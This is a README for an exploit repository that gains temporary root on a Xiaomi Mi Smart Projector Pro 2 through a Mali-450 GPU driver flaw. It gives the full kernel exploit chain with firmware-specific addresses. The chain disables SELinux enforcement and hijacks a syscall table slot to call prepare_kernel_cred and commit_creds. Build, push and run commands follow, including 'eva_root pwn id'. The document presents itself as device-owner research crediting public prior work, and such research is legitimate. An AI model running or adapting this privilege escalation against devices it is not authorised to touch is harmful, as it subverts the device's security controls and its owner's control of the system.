# Mi Smart Projector Pro 2 (MiProjM05, `eva`): temporary root

`adb shell` (uid 2000) to uid 0 with SELinux permissive on a Xiaomi Mi Smart
Projector Pro 2, in four GPU writes through the Mali-450 write-back unit.
Nothing is written to flash, so the root ends at the next reboot.

| | |
|---|---|
| Device | Xiaomi Mi Smart Projector Pro 2 (also sold as Mi Smart Projector 2 Pro), model `MiProjM05`, product `eva` |
| Kernel | Linux `4.9.113-gec5c29f915a5`, ARM 32-bit, built 2022-08-01 |
| Result | `uid=0`, `getenforce` = Permissive, until reboot |

Verified on one unit. The addresses are for that firmware build, and another
build will panic the kernel.

## The chain

```
1. selinux_enforcing  (phys 0x018eb0d8) := 0
2. sys_call_table[399] (phys 0x00308ec0) := prepare_kernel_cred (0xc034e308)
3. syscall(399, 0) -> a fresh root cred
4. sys_call_table[399] := commit_creds (0xc034dca8); syscall(399, cred)
```

The driver lets userspace bind any physical page to the GPU, because the range
check in `mali_mem_validation_check()` is compiled out in the Amlogic Utgard
tree. `eva_root` binds the target page, then patches the destination and the
clear colour of the driver's own in-flight PP job from an `ioctl()` interposer,
so a 1x1 `glClear` writes the value. Each source is cited with a commit-pinned
link in `src/eva_root.c`.

## Build and run

```sh
make NDK=/path/to/ndk
adb push eva_root /data/local/tmp/ && adb shell chmod 755 /data/local/tmp/eva_root
adb shell /data/local/tmp/eva_root selftest    # must print WRITE PRIMITIVE PROVEN
adb shell /data/local/tmp/eva_root pwn id
```

`selftest` proves the write on a page the process owns. If it does not print
`WRITE PRIMITIVE PROVEN`, stop: the kernel writes would land as garbage.

## Prior art

The technique is public. This repo adds a verified instance on one device.

- [lr-m/RIPMaliUtgard](https://github.com/lr-m/RIPMaliUtgard): the original research. It has no licence, so it is credited and nothing is vendored.
- [Yeuoly/mitv4-utgard-lpe](https://github.com/Yeuoly/mitv4-utgard-lpe) (MIT): the same driver flaw on a MiTV4.
- [wuying2021/mibox3s-utgard-lpe](https://github.com/wuying2021/mibox3s-utgard-lpe) (MIT): Mi Box 3S port, source of the `sys_call_table` slot chain.

## Scope

For research and for hardware you own. It needs an `adb shell` foothold or a
local app, and it is not a remote exploit. No CVE is claimed. No warranty, use
at your own risk.

MIT, see [LICENSE](LICENSE).
